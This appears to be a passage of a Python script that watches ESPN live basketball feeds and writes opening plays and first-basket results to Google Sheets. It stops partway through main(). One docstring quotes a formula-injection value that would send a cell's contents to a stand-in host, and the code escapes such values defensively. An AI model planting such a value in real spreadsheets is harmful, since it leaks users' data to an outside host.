"""
FIRST BASKET TRACKER -- LIVE PLAY BY PLAY (opening plays, real-time)
----------------------------------------------------------------------------
One league per run: the WNBA by default, the NBA with FIRSTIQ_LEAGUE=nba.
Everything that differs between them (sheet, ESPN feed, teams, post-tip
window) is in leagues.py; the file name is historical. live-playbyplay.yml
runs both leagues each cycle, one after the other, through
wnba_playbyplay_cycle.py.

The main pipeline (a separate, private repo) only captures a game's
opening plays once it's logged the ENTIRE game as final -- that can be
1-2+ hours after the first basket itself actually happened.

This script closes that gap: it checks TODAY's scoreboard directly (no
dependency on any other tab or script), and for any game currently in
progress or just finished, fetches and upserts its opening plays into the
'Play By Play' tab right away. Runs on a schedule via live-playbyplay.yml
in this same repo.

Captures every play up through the point where BOTH teams have logged
their own first scoring play -- not a fixed early-game time window. A
fixed window (this used to stop at the first 4 minutes of Q1) silently
drops the "First Team Basket" market whenever the slower-scoring team
doesn't get on the board that early, which happens often enough to
matter. There's no reliable time bound for "how long until both teams
have scored," so this just keeps capturing until it actually happens --
but never past the end of period 1 (hard stop, 2026-11-15). Plays are put
in game order first (ESPN's array is in entry order), a score is counted
the app's way (flagged, at least 1 point, one of the two teams), and a
feed that contradicts itself is not written. A capture left incomplete is
repaired the next morning by bball-bots' wnba_playbyplay_tab.py.

Safe to re-run: upserts (replaces) rows for any event ID it touches, never
appends duplicates. Skips a game without fetching it only when it is done:
its saved rows show both teams scored, its Live First Basket row exists,
and the scoreboard no longer shows it in period 1. A captured game is
fetched again on every poll while it is in period 1 (ESPN enters some
scores late -- free throws at 11:16 entered after a three at 10:51 -- and
corrects others) and until its first-basket row is written. A re-fetch
that reads the same as the saved rows writes nothing; one that differs
replaces the game's rows; a first basket that changed is corrected in the
game's one Live First Basket row. An already-final game is NOT skipped on
that alone, since a game being over doesn't mean a *previous* run captured
both teams. A feed whose running score does not start from 0-0 is
rejected for that poll.

Lives in its own public repo (separate from the actual picks/scoring
pipeline) specifically so it can poll frequently without any GitHub
Actions minutes budget concern -- public repos get unlimited minutes on
standard runners, private repos are capped. This script contains no
prediction/scoring logic, just a live ESPN scoreboard watcher, so keeping
it public costs nothing competitively.

Also double-duties as the trigger for an extra, one-off run of the main
pipeline's intraday-updates workflow a few minutes into a game's Q1 --
that workflow otherwise only runs on a fixed 2-hour clock, which can leave
picks/injury status stale for up to ~2 hours right after a game actually
tips off. Requires a MAIN_PIPELINE_DISPATCH_TOKEN secret (a GitHub token
with permission to dispatch workflows on the private pipeline repo); if
that secret isn't set, this feature just quietly no-ops.

WRITING PLAY BY PLAY: one spreadsheets.batchUpdate per poll that swaps
only the games that changed and appends new ones (pbp_rows.py), inside
the clock window (write_window.py). Never a full-tab write.

DRY RUN: with FIRSTIQ_DRY_RUN set (or --dry-run), a poll reads the sheet
and ESPN exactly as usual, prints every row it would write and every
dispatch it would send, and writes and dispatches nothing. See
dry_run_enabled().
"""

import os
import sys
import time
import traceback
from datetime import datetime, timezone
from zoneinfo import ZoneInfo

import gspread
import leagues
import pbp_rows
import sheets as sheets_client
import write_window
from curl_cffi import requests
from google.oauth2.service_account import Credentials
from tenacity import (
    retry,
    retry_if_exception,
    stop_after_attempt,
    wait_exponential_jitter,
)

CREDENTIALS_PATH = os.environ.get("GOOGLE_CREDENTIALS_PATH", "gcreds.json")
PBP_SHEET_NAME = "Play By Play"
LOCAL_TZ = ZoneInfo("America/New_York")

# Which league this process works on: its sheet, its ESPN feed, its real
# teams and their codes, its post-tip window. Resolved once, here, from
# FIRSTIQ_LEAGUE; an unknown value raises and the run stops. See leagues.py.
LEAGUE = leagues.resolve()

WRITE_SCOPES = ["https://www.googleapis.com/auth/spreadsheets", "https://www.googleapis.com/auth/drive"]
# A dry run asks Google for a token that cannot write at all.
READ_ONLY_SCOPES = ["https://www.googleapis.com/auth/spreadsheets.readonly",
                    "https://www.googleapis.com/auth/drive.readonly"]

# How a typed cell has to start for Sheets to run it as a formula. See
# typed_as_text().
FORMULA_STARTS = ("=", "+", "-", "@")

DRY_RUN_ENV_VAR = "FIRSTIQ_DRY_RUN"
_DRY_RUN_OFF = {"", "0", "false", "no", "off"}

PBP_HEADER = ["Event ID", "Date", "Matchup", "Period", "Clock", "Seconds Remaining", "Team",
              "Away Score", "Home Score", "Play", "Scoring Play (Y/N)"]

# The longest a change to the Play By Play tab can take, retries included,
# for the clock window (write_window.py): a write is not STARTED unless it
# would finish inside the watcher's window even if every retry runs.
#   - the poll's write: ONE batchUpdate, a POST, never retried (60s). It
#     grows the grid itself (insertDimension, appendCells), so there is no
#     separate resize any more;
#   - creating the tab: add_worksheet (a POST) plus its header, a PUT that
#     sheets.py retries (up to 379s).
PBP_WRITE_BUDGET_SECONDS = sheets_client.worst_case_seconds(retried=False)
PBP_CREATE_BUDGET_SECONDS = (sheets_client.worst_case_seconds(retried=False)
                             + sheets_client.worst_case_seconds(retried=True))

FB_SHEET_NAME = "Live First Basket"
FB_HEADER = ["Event ID", "Date", "Matchup", "Player", "Athlete ID", "Team", "Position",
             "Method", "Period", "Clock", "Captured At"]

# The main pipeline's intraday refresh (injuries/picks/odds) otherwise only
# runs on a fixed 2-hour clock, which can leave picks stale for up to ~2
# hours right after a game actually tips off -- exactly when an OUT/GTD
# player's status is most likely to have just changed. This repo already
# polls every 5 minutes during game windows, so it double-duties as the
# trigger: once a game is a few minutes into Q1, fire an extra one-off
# intraday run via the GitHub API instead of waiting for the clock.
MAIN_PIPELINE_REPO = "FirstIQ/bball-bots"
MAIN_PIPELINE_INTRADAY_WORKFLOW = "intraday-updates.yml"
MAIN_PIPELINE_BRANCH = "master"
DISPATCH_LOG_SHEET_NAME = "Post-Tip Dispatch Log"
DISPATCH_LOG_HEADER = ["Event ID", "Date", "Matchup", "Dispatched At"]

# Second dispatch, fired at a different moment and for a different
# reason: once BOTH teams have logged their own first scoring play, the
# first basket and both first-team-baskets are decided, so the picks
# riding on them can be graded immediately instead of sitting Pending
# until the 8am pipeline builds Game Log. Kept in its own log tab so the
# two dispatches dedupe independently -- a game fires each exactly once.
MAIN_PIPELINE_GRADING_WORKFLOW = "live-grading.yml"
GRADING_DISPATCH_LOG_SHEET_NAME = "Live Grading Dispatch Log"

# Simple in-run cache -- same athlete can be the first-basket scorer looked
# up at most once per run anyway, but avoids re-hitting ESPN if it ever is.
# Keyed by league as well: ESPN numbers each league's athletes separately.
_athlete_cache = {}


def dry_run_enabled(argv=None):
    """True when this run must write nothing and dispatch nothing.

    On with --dry-run, or with FIRSTIQ_DRY_RUN set to anything that is not
    plainly "off". An unreadable value counts as ON: a misread switch has
    to fail toward not writing to the production sheet."""
    if "--dry-run" in (sys.argv[1:] if argv is None else argv):
        return True
    return os.environ.get(DRY_RUN_ENV_VAR, "").strip().lower() not in _DRY_RUN_OFF


def _is_retryable(exc):
    """5xx, timeouts, and connection errors only -- never 4xx (won't fix
    itself on retry)."""
    if isinstance(exc, (requests.exceptions.ConnectionError, requests.exceptions.Timeout)):
        return True
    if isinstance(exc, requests.exceptions.HTTPError):
        resp = getattr(exc, "response", None)
        return resp is not None and resp.status_code >= 500
    return False


@retry(
    stop=stop_after_attempt(3),
    wait=wait_exponential_jitter(initial=2, max=8),
    retry=retry_if_exception(_is_retryable),
    reraise=True,
)
def _get(url, **kwargs):
    """Same retry policy as the main pipeline's ESPNSource (firstiq/sources/
    espn.py) -- 3 attempts, ~2s/4s/8s exponential backoff, only on 5xx/
    timeout/connection errors. This repo intentionally stays independent of
    firstiq (no shared import, see module docstring), so the policy is
    duplicated here rather than shared."""
    resp = requests.get(url, impersonate="chrome", timeout=15, **kwargs)
    resp.raise_for_status()
    return resp


def get_player(athlete_id):
    """Resolves an athlete ID to name/position via ESPN's athlete endpoint --
    same source and shape the main pipeline's own lookup uses, kept
    independent here since this repo is intentionally self-contained."""
    cache_key = (LEAGUE.key, athlete_id)
    if cache_key in _athlete_cache:
        return _athlete_cache[cache_key]
    try:
        data = _get(LEAGUE.athlete_url(athlete_id)).json()
        name = data.get("fullName") or data.get("displayName") or "UNKNOWN"
        # "position": null is a real ESPN answer (an athlete with no listed
        # position), not a failed lookup.
        pos = (data.get("position") or {}).get("abbreviation", "")
        result = {"name": name, "position": pos[0] if pos else ""}
    except Exception:
        # Don't cache a transient lookup failure as a resolved "UNKNOWN"
        # athlete -- that would poison this event's first-basket record for
        # the rest of the run. Return None: find_first_basket then returns
        # None, no first-basket row is written, and main() keeps fetching
        # the game on every poll until the row is written.
        return None
    _athlete_cache[cache_key] = result
    return result


def get_abbr(full_name, espn_fallback):
    return LEAGUE.team_abbr.get(full_name, espn_fallback)


def parse_clock_to_seconds(display_value):
    """'9:47' -> 587; '45.3' -> 45 (ESPN's last-minute format, which used
    to come back None and drop the period's final minute)."""
    try:
        if ":" not in display_value:
            whole, tenths = display_value.split(".")
            return int(whole) if tenths.isdigit() else None
        minutes, seconds = display_value.split(":")
        return int(minutes) * 60 + int(seconds)
    except (ValueError, AttributeError, TypeError):
        return None


def _int_or_none(value):
    try:
        return int(value)
    except (TypeError, ValueError):
        return None


def in_game_order(plays):
    """Period 1 plays with a readable clock, in GAME order: period, clock
    running down, then ESPN's sequenceNumber. ESPN's array is in entry
    order, which is not game order (BKN @ CLE, 2026-10-24: free throws at
    11:16 were entered after a three at 10:51). Same key as the app's
    basketball orderKey and bball-bots' wnba_playbyplay_tab.py.

    Period 1 only: the opening is never read past it (hard stop, decided
    2026-11-15)."""
    keyed = []
    for i, play in enumerate(plays):
        if play.get("period", {}).get("number") != 1:
            continue
        seconds = parse_clock_to_seconds(play.get("clock", {}).get("displayValue", ""))
        if seconds is None:
            continue
        sequence = _int_or_none(play.get("sequenceNumber"))
        keyed.append(((-seconds, sequence if sequence is not None else i, i), play))
    return [play for _, play in sorted(keyed, key=lambda kp: kp[0])]


def counts_as_score(play, team_ids):
    """The app's rule: flagged scoring, worth at least 1 point, by one of
    the game's two teams."""
    return (play.get("scoringPlay", False) is True
            and (_int_or_none(play.get("scoreValue")) or 0) >= 1
            and play.get("team", {}).get("id") in team_ids)


def reaches_past_period_1(plays):
    return any((play.get("period", {}).get("number") or 0) > 1 for play in plays)


def event_already_captured(rows_for_event):
    """True if the already-captured rows for this event show both teams
    have logged their own first scoring play (fetch_game_data() stops right
    after that point). Deliberately does NOT special-case a "post"/final
    game: a game being over doesn't mean a previous run under the old
    fixed-window logic actually captured both teams.

    Captured is not the same as done: main() still re-fetches a captured
    game while the scoreboard shows it in period 1 (ESPN enters some scores
    late and corrects others) and until its Live First Basket row exists."""
    scoring_teams = {row[6] for row in rows_for_event if len(row) > 10 and row[10] == "Y"}
    return len(scoring_teams) >= 2


def in_period_one(event):
    """The scoreboard shows the game live in period 1: the only time a
    captured opening can still change (a late entry, a correction)."""
    status = event.get("status", {})
    return status.get("type", {}).get("state") == "in" and status.get("period") == 1


def as_cell_text(value):
    """A value as the sheet hands it back: text, None as blank."""
    return "" if value is None else str(value)


def same_first_basket(saved_cells, fetched_cells):
    """True if a saved Live First Basket row's Player..Clock (columns D-J)
    reads the same as a fetched first basket's. Compared as text, ignoring
    surrounding whitespace -- except Clock, which is also equal when both
    read as the same number of seconds. The row is appended USER_ENTERED,
    so Sheets may store "11:16" as a time and hand back "11:16:00" (not
    checked against the live sheet); without this, every period-1 poll
    would "correct" an unchanged row."""
    def cells(row):
        row = [as_cell_text(c).strip() for c in list(row)[:7]]
        return row + [""] * (7 - len(row))

    def clock_seconds(text):
        parts = text.split(":")
        if len(parts) == 3 and parts[2] == "00":
            text = ":".join(parts[:2])
        return parse_clock_to_seconds(text)

    saved, fetched = cells(saved_cells), cells(fetched_cells)
    if saved[:6] != fetched[:6]:
        return False
    if saved[6] == fetched[6]:
        return True
    seconds = clock_seconds(saved[6])
    return seconds is not None and seconds == clock_seconds(fetched[6])


def same_cells(a, b, width):
    """True if two rows read the same in their first `width` cells."""
    def cells(row):
        row = [as_cell_text(c) for c in list(row)[:width]]
        return row + [""] * (width - len(row))
    return cells(a) == cells(b)


def current_period_and_clock(event):
    """Reads (period, seconds_remaining) straight off the scoreboard's own
    status block for this event -- no extra API call needed."""
    status = event.get("status", {})
    period = status.get("period")
    seconds_remaining = parse_clock_to_seconds(status.get("displayClock", ""))
    return period, seconds_remaining


def is_a_few_minutes_into_first_quarter(event):
    """Inside the league's post-tip window: three to nine minutes into Q1,
    wide enough to be caught by a 5-minute poll. The window is in seconds
    LEFT on the clock, so it differs by quarter length (leagues.py)."""
    period, seconds_remaining = current_period_and_clock(event)
    if period != 1 or seconds_remaining is None:
        return False
    low, high = LEAGUE.post_tip_window
    return low <= seconds_remaining <= high


def trigger_main_pipeline_workflow(token, workflow):
    """Fires a workflow_dispatch on one of the main (private) pipeline
    repo's workflows. Returns True on success; never raises, so a
    dispatch failure never takes down this run's actual play-by-play work.

    Both of the pipeline's workflows run every league, so the same dispatch
    serves whichever league this run is watching."""
    if dry_run_enabled():
        # main() never gets here in a dry run. This is the second lock.
        print(f"    DRY RUN: not dispatching {workflow}.")
        return False
    url = f"https://api.github.com/repos/{MAIN_PIPELINE_REPO}/actions/workflows/{workflow}/dispatches"
    try:
        resp = requests.post(
            url,
            json={"ref": MAIN_PIPELINE_BRANCH},
            headers={
                "Authorization": f"Bearer {token}",
                "Accept": "application/vnd.github+json",
            },
            impersonate="chrome",
            timeout=15,
        )
        return resp.status_code == 204
    except Exception as e:
        print(f"    Could not trigger main pipeline workflow {workflow}: {e}")
        return False


def get_todays_events(league=None):
    """Today's scoreboard for `league` (default: this run's league). The
    gate and the self-chain pass a league to look at each one in turn."""
    # datetime.now() is naive and reads UTC on GitHub Actions runners --
    # between 8pm-midnight ET, UTC has already rolled to the next calendar
    # date, which would silently pull tomorrow's slate instead of today's.
    target_str = datetime.now(LOCAL_TZ).strftime("%Y%m%d")
    return _get((league or LEAGUE).scoreboard_url(target_str)).json().get("events", [])


def format_shot_method(type_text, points):
    """Turns ESPN's verbose shot-type text (e.g. "Pullup Jump Shot",
    "Driving Layup Shot") plus the point value into a short label like
    "3-Pointer" or "Layup", matching the plain "layup, 3pt, etc." vocab
    the tracker/notification should show instead of ESPN's raw wording."""
    t = (type_text or "").lower()
    if "dunk" in t:
        base = "Dunk"
    elif "layup" in t:
        base = "Layup"
    elif "hook" in t:
        base = "Hook Shot"
    elif "tip" in t:
        base = "Tip-In"
    else:
        base = "Jump Shot"
    if points == 3:
        return "3-Pointer" if base == "Jump Shot" else f"3PT {base}"
    return base


def find_first_basket(plays, team_id_to_name):
    """The game's first score in period 1, in game order, by the app's
    rule (see counts_as_score). Period 1 only: on 401857190 a broken live
    feed showed every period 1 shot missed, and this recorded a period 3
    layup as the first basket -- a row that, once the game left period 1,
    was never revisited.

    Only the FIRST counted score is ever the answer. If it has no scorer
    yet (no participant, or one with no athlete id) or the scorer's lookup
    fails, this returns None and the next poll tries again -- it never
    moves on to the next scorer, who did not score first."""
    for play in in_game_order(plays):
        if not counts_as_score(play, team_id_to_name):
            continue
        participants = play.get("participants") or []
        first = participants[0] if participants else {}
        athlete = first.get("athlete") if isinstance(first, dict) else None
        athlete_id = athlete.get("id") if isinstance(athlete, dict) else None
        if not athlete_id:
            return None  # the first score has no scorer yet -- retry next poll
        player = get_player(athlete_id)
        if player is None:
            return None  # unresolved lookup -- retry this event on the next poll
        team_id = play.get("team", {}).get("id", "")
        points = play.get("scoreValue") or play.get("pointsAttempted")
        return {
            "name": player["name"],
            "athlete_id": athlete_id,
            "position": player["position"],
            "team": team_id_to_name.get(team_id, team_id or ""),
            "method": format_shot_method(play.get("type", {}).get("text", ""), points),
            "period": play.get("period", {}).get("number"),
            "clock": play.get("clock", {}).get("displayValue", ""),
        }
    return None


class UntrustedFeed(Exception):
    """The feed contradicts itself. Nothing is written for the game this
    poll; the next poll tries again."""


def fetch_game_data(event_id):
    """Returns (rows, fully_captured, first_basket) from a single fetch.
    rows covers every play up through the point where both teams have
    logged their own first scoring play (fully_captured=True at that
    point) -- see the module docstring for why this isn't a fixed time
    window. first_basket is the resolved scorer of the game's actual first
    basket (see find_first_basket), independent of that per-team cutoff."""
    data = _get(LEAGUE.summary_url(event_id)).json()
    if "plays" not in data:
        raise ValueError(f"Event {event_id}: summary response has no 'plays' key -- ESPN response shape may have changed.")
    plays = data["plays"]
    competitors = data["header"]["competitions"][0]["competitors"]
    team_id_to_name = {c["team"]["id"]: c["team"]["displayName"] for c in competitors}
    side_ids = {c["homeAway"]: c["team"]["id"] for c in competitors}

    first_basket = find_first_basket(plays, team_id_to_name)

    rows = []
    teams_scored = set()
    fully_captured = False
    max_score = {"away": 0, "home": 0}
    for play in in_game_order(plays):
        period = play.get("period", {}).get("number")
        clock_display = play.get("clock", {}).get("displayValue", "")
        seconds_remaining = parse_clock_to_seconds(clock_display)
        team_id = play.get("team", {}).get("id", "")
        if (play.get("scoringPlay", False) is True and (_int_or_none(play.get("scoreValue")) or 0) >= 1
                and team_id and team_id not in team_id_to_name):
            raise UntrustedFeed(f"scoring play by team {team_id!r}, not one of this game's two teams")
        team_name = team_id_to_name.get(team_id, team_id or "")
        away_score = play.get("awayScore", "")
        home_score = play.get("homeScore", "")
        text = play.get("text", "")
        is_score = counts_as_score(play, team_id_to_name)
        # No None in a row: Sheets SKIPS a null in values.update and keeps
        # the cell's old content -- another game's value, with no clear().
        rows.append(tuple("" if cell is None else cell for cell in (
            period, clock_display, seconds_remaining, team_name, away_score, home_score, text,
            "Y" if is_score else "N")))
        max_score["away"] = max(max_score["away"], _int_or_none(away_score) or 0)
        max_score["home"] = max(max_score["home"], _int_or_none(home_score) or 0)
        if is_score:
            teams_scored.add(team_id)
        if len(teams_scored) >= 2:
            fully_captured = True
            break

    # The running score must be explained by the saved scoring plays.
    for side in ("away", "home"):
        if max_score[side] > 0 and side_ids[side] not in teams_scored:
            raise UntrustedFeed(f"running score shows the {side} team with {max_score[side]} point(s) "
                                f"but no saved play is its score")

    # Period 1 is over with only one team on the board: that team's
    # opponent truly first scores later, and the capture is done. With
    # NEITHER team on the board it is not done -- no real game goes a
    # period without a score; a broken feed does -- so it is re-fetched.
    if not fully_captured and teams_scored and reaches_past_period_1(plays):
        fully_captured = True

    check_starts_from_nil_nil(plays, team_id_to_name, side_ids)
    return rows, fully_captured, first_basket


def in_entry_order(plays):
    """The same plays as in_game_order() (period 1, readable clock), in
    ESPN's ENTRY order: sequenceNumber, falling back to array position."""
    keyed = []
    for i, play in enumerate(plays):
        if play.get("period", {}).get("number") != 1:
            continue
        if parse_clock_to_seconds(play.get("clock", {}).get("displayValue", "")) is None:
            continue
        sequence = _int_or_none(play.get("sequenceNumber"))
        keyed.append(((sequence if sequence is not None else i, i), play))
    return [play for _, play in sorted(keyed, key=lambda kp: kp[0])]


def _nil_nil_problem(ordered_plays, team_id_to_name, side_of):
    """Why the running score in this order does not start from 0-0, or None
    if it does. See check_starts_from_nil_nil."""
    def score(play, side):
        return _int_or_none(play.get(f"{side}Score")) or 0

    for play in ordered_plays:
        if not counts_as_score(play, team_id_to_name):
            for side in ("away", "home"):
                if score(play, side) > 0:
                    return (f"running score shows the {side} team with {score(play, side)} "
                            f"point(s) before the game's first score")
            continue
        scorer = side_of.get(play.get("team", {}).get("id"))
        other = "home" if scorer == "away" else "away"
        value = _int_or_none(play.get("scoreValue")) or 0
        if score(play, other) > 0:
            return f"at the game's first score the {other} team already shows {score(play, other)} point(s)"
        if score(play, scorer) > value:
            return f"the game's first score is worth {value} but shows the {scorer} team with {score(play, scorer)}"
        return None
    return None


def check_starts_from_nil_nil(plays, team_id_to_name, side_ids):
    """Raises UntrustedFeed unless the running score starts from 0-0. Before
    the first counted score no play may show either side above 0; at it,
    the other side must still be at 0 and the scorer's side no higher than
    the play is worth. A blank or unreadable score counts as 0, so a made
    shot that shows 0-0 (ESPN sometimes fills the running score in later)
    is accepted.

    The rule is checked in game (clock) order AND in ESPN's entry order,
    and the feed is rejected only when BOTH fail. ESPN numbers the running
    score as plays are ENTERED: a free throw at 11:16 entered after a
    layup at 10:20 shows the score as of its entry, so in clock order it
    is a first score with the other side already on the board. Checking
    clock order alone would reject that real game on every poll."""
    side_of = {team_id: side for side, team_id in side_ids.items()}
    in_clock_order = _nil_nil_problem(in_game_order(plays), team_id_to_name, side_of)
    if in_clock_order is None:
        return
    if _nil_nil_problem(in_entry_order(plays), team_id_to_name, side_of) is None:
        return
    raise UntrustedFeed(in_clock_order)


def get_or_create_tab(spreadsheet, sheet_name, header, dry_run=False, may_create=None):
    """The tab, created with its header if it is missing. A dry run creates
    nothing: it says so and returns None, which reads as an empty tab. So
    does a run whose `may_create()` answers False when the tab is found
    missing (Play By Play: outside the clock window). It is asked only
    then, so a tab that exists never triggers the window's warning."""
    try:
        return spreadsheet.worksheet(sheet_name)
    except gspread.WorksheetNotFound:
        if dry_run:
            print(f"DRY RUN: would create the '{sheet_name}' tab, which doesn't exist yet.")
            return None
        if may_create is not None and not may_create():
            print(f"'{sheet_name}' tab doesn't exist yet -- NOT creating it now (outside this "
                  f"watcher's window for it); the next poll inside the window will.")
            return None
        print(f"'{sheet_name}' tab doesn't exist yet -- creating it.")
        ws = spreadsheet.add_worksheet(title=sheet_name, rows=2000, cols=len(header))
        # Keyword form: gspread has swapped this argument order once
        # already and accepts the old one only through a shim that
        # detects (str, list). Positional is a bet on which major
        # version is installed at run time.
        ws.update(range_name="A1", values=[header], value_input_option="USER_ENTERED")
        return ws


def typed_as_text(rows):
    """Rows for a USER_ENTERED append, with nothing in them Sheets can run.

    USER_ENTERED makes Sheets read each value as if it were typed into the
    cell, so a string that starts with = + - or @ becomes a formula. The
    names, IDs, shot method and clock in these rows come from ESPN's API:
    an athlete named =IMPORTDATA("https://example.com/?"&A1) would have
    run in the production sheet.

    An apostrophe in front tells Sheets "this is text". Sheets does not
    show it, so every reader still gets the value ESPN sent. Leading
    whitespace is skipped before the check, to be safe. Every other value
    passes through, which is why this is not a switch to RAW: RAW would
    store today's dates, numbers and clocks as text and could change what
    the app and the grader read."""
    return [["'" + cell if isinstance(cell, str) and cell.lstrip().startswith(FORMULA_STARTS) else cell
             for cell in row] for row in rows]


def utc_now():
    """The clock the write window is checked against. Read again right
    before each write, never cached for the poll."""
    return datetime.now(timezone.utc)


def pbp_window_check(league, budget_seconds, action):
    """True if the watcher may start `action` on the Play By Play tab now.
    If not, says so loudly (a GitHub warning annotation) and returns
    False: the work stays for the next poll inside the window."""
    allowed, why = write_window.may_write(league.pbp_write_window, utc_now(), budget_seconds)
    if not allowed:
        print(f"::warning::{league.name}: NOT {action} '{PBP_SHEET_NAME}': {why}. Nothing in the tab "
              f"was changed; the next poll inside the window will do it. The tab belongs to "
              f"bball-bots' morning job from {league.morning_job_pbp_window}.")
    return allowed


def data_rows(ws):
    """Every row under the header. An empty tab, or one a dry run did not
    create, has none."""
    return ws.get_all_values()[1:] if ws is not None else []


def report_edit_access(client, spreadsheet_id):
    """Dry run only: asks Drive whether this service account could have
    written to the sheet, so a missing Editor share shows up here and not
    as a failed first write on a game night. One read; changes nothing."""
    try:
        response = client.http_client.request(
            "get", f"https://www.googleapis.com/drive/v3/files/{spreadsheet_id}",
            params={"fields": "capabilities(canEdit)", "supportsAllDrives": "true"})
        can_edit = response.json()["capabilities"]["canEdit"]
    except Exception as e:
        # The reason is the error's type and HTTP status, never its text:
        # this repo's Actions logs are public, and Drive's messages name the
        # file and the Google Cloud project.
        status = sheets_client._status_code(e)
        reason = type(e).__name__ + (f", HTTP {status}" if status else "")
        hint = " -- 403 usually means the Drive API is not enabled for the service account's project" \
            if status == 403 else ""
        print(f"DRY RUN: the service account can edit this sheet: unknown ({reason}){hint}")
        return
    # Drive's answer is about the account, not about this run's read-only
    # token -- but that is Google's documented behaviour, not something this
    # repo has seen fail, so the line says whose answer it is.
    if can_edit:
        print("DRY RUN: the service account can edit this sheet: yes (as Drive reports it)")
    else:
        print("DRY RUN: the service account can edit this sheet: NO (as Drive reports it) -- a real run "
              "would fail on its first write. Share the sheet with the service account as Editor.")


def write_play_by_play(league, spreadsheet, pbp_ws, updates, dry_run):
    """Writes this poll's games to Play By Play in ONE batchUpdate and
    returns the event IDs it did NOT write (their grading waits).

    Built from a RE-READ of the tab taken just before the write, not from
    the read at the top of main(): between the two came a scoreboard fetch
    and an ESPN fetch per live game, easily tens of seconds. Every row
    number in the batch comes from this re-read.

    The other writer is bball-bots' morning job, in a different repository:
    no GitHub concurrency group can see it, and Sheets has no conditional
    write. What keeps them apart is the clock window (write_window.py): this
    watcher changes the tab only from 15:00 to 10:00 UTC, the morning job
    only from 10:30 to 14:45, and every run -- a workflow_dispatch included
    -- checks it immediately before writing. A swap built on row numbers
    the other writer has since moved would delete another game's rows
    (tests/test_row_writes.py, the held-response race)."""
    current = pbp_ws.get_all_values() if pbp_ws is not None else []
    sheet_id = pbp_ws.id if pbp_ws is not None else 0
    requests, swapped, appended, split = pbp_rows.plan_write(current, updates, sheet_id, PBP_HEADER)

    for event_id, why in split.items():
        print(f"::error::{league.name}: event {event_id}'s rows in '{PBP_SHEET_NAME}' are not one block "
              f"({why}). NOT writing it, this poll or any later one, until you repair it by hand: keep "
              f"one block of its rows and delete the others (or delete them all; the morning job "
              f"re-captures a missing game). Nothing repairs a split game automatically.")
    sent = {event_id: updates[event_id] for event_id in [*swapped, *appended]}
    summary = (f"{len(swapped)} swapped, {len(appended)} appended game(s), "
               f"{sum(len(rows) for rows in sent.values())} row(s) sent")
    if not requests:
        return set(split)

    if dry_run:
        allowed, why = write_window.may_write(league.pbp_write_window, utc_now(), PBP_WRITE_BUDGET_SECONDS)
        print(f"DRY RUN: the clock window ({league.pbp_write_window}) would "
              + ("allow this write now." if allowed else f"NOT allow this write now: {why}."))
        print(f"DRY RUN: would send ONE batchUpdate to '{PBP_SHEET_NAME}' ({len(requests)} request(s)): "
              f"{len(swapped)} game(s) swapped, {len(appended)} appended; the tab's grid has "
              f"{pbp_ws.row_count if pbp_ws is not None else 0} row(s). The requests, in order:")
        for line in pbp_rows.describe(requests):
            print(f"    {line}")
        print("DRY RUN: the same rows, game by game:")
        for event_id, rows in sent.items():
            print(f"  {event_id} ({'swapped' if event_id in swapped else 'appended'}, {len(rows)} row(s)):")
            for row in rows:
                print(f"    {row}")
        return set()

    if pbp_ws is None:
        # Not created this poll (outside the window, for the longer budget
        # creating takes). The next poll inside the window creates it.
        print(f"  '{PBP_SHEET_NAME}' does not exist yet -- nothing written this poll.")
        return set(updates)
    # Checked immediately before the call: everything since the top of the
    # poll took time of its own.
    if not pbp_window_check(league, PBP_WRITE_BUDGET_SECONDS, "writing"):
        return set(updates)

    print(f"Writing Play By Play: {summary}.")
    started = time.monotonic()
    try:
        # A POST: sheets.py sends it once and never again. If Google applied
        # it and then errored, the next poll re-reads the tab and finds the
        # games already written (an unchanged re-fetch writes nothing).
        spreadsheet.batch_update({"requests": requests})
    except Exception:
        print(f"Play By Play write [{league.key}]: FAILED {time.monotonic() - started:.2f}s in, while "
              f"sending {summary}. It is one batchUpdate, applied whole or not at all, and it is not "
              f"retried: the next poll re-reads the tab and works from what is there.")
        raise
    written_in = time.monotonic() - started

    # The read-back check, by content: each written game is one block of
    # exactly the rows sent, and every other game reads as it did. A
    # mismatch is reported, never retried.
    after = pbp_ws.get_all_values()
    problems = pbp_rows.check_written(current, after, sent)
    print(f"Play By Play write [{league.key}]: {summary}; read back {pbp_rows.data_row_count(after)} "
          f"data row(s), check {'passed' if not problems else 'FAILED'}; the write took "
          f"{written_in:.2f}s, {time.monotonic() - started:.2f}s in all.")
    for problem in problems:
        print(f"::error::{league.name}: '{PBP_SHEET_NAME}' read-back after the write: {problem}. Another "
              f"writer may have changed the tab during this write -- check it before trusting live grading.")
    return set(split)


def main():
    league = LEAGUE
    dry_run = dry_run_enabled()
    problem = leagues.sheet_problem(league)
    if problem:
        raise SystemExit(f"{league.name}: {problem} -- stopping before anything is fetched "
                         f"or opened. See leagues.py.")
    print(f"=== {league.name} live play by play ===")
    if dry_run:
        print("DRY RUN: reading as usual; nothing will be written and nothing dispatched.")

    creds = Credentials.from_service_account_file(
        CREDENTIALS_PATH, scopes=READ_ONLY_SCOPES if dry_run else WRITE_SCOPES)
    # sheets_client.authorize(), not gspread.authorize(): this script is
    # the heaviest Sheets consumer in the system (a poll every 5 minutes,
    # four full-tab reads and a Play By Play write each time) and shares one
    # service account -- and therefore one per-minute quota -- with the main
    # pipeline. Bare gspread turns a 429 into a dead run. See sheets.py.
    # In a dry run the client also refuses to send anything but a read.
    client = sheets_client.authorize(creds, read_only=dry_run)
    spreadsheet = client.open_by_key(league.spreadsheet_id)
    if dry_run:
        report_edit_access(client, league.spreadsheet_id)

    print("Checking today's scoreboard for live/finished games...")
    events = get_todays_events()

    pbp_ws = get_or_create_tab(
        spreadsheet, PBP_SHEET_NAME, PBP_HEADER, dry_run,
        may_create=lambda: pbp_window_check(league, PBP_CREATE_BUDGET_SECONDS, "creating"))
    pbp_values = pbp_ws.get_all_values() if pbp_ws is not None else []
    existing_rows = pbp_values[1:]
    if dry_run and pbp_ws is not None:
        # Before anything is written for real: is every game one block (a
        # split game is never written), and does any row hold data right of
        # K (new games land below the last row with data in ANY column)?
        for line in pbp_rows.tab_report(pbp_values, PBP_SHEET_NAME):
            print(f"DRY RUN: {line}")

    fb_ws = get_or_create_tab(spreadsheet, FB_SHEET_NAME, FB_HEADER, dry_run)
    # Event ID -> the saved Live First Basket row (the first one, if a
    # game ever had two), so a re-fetch can tell whether it changed.
    fb_saved = {}
    for r in data_rows(fb_ws):
        if r and r[0] and r[0] not in fb_saved:
            fb_saved[r[0]] = r
    fb_known_event_ids = set(fb_saved)

    dispatch_token = os.environ.get("MAIN_PIPELINE_DISPATCH_TOKEN")
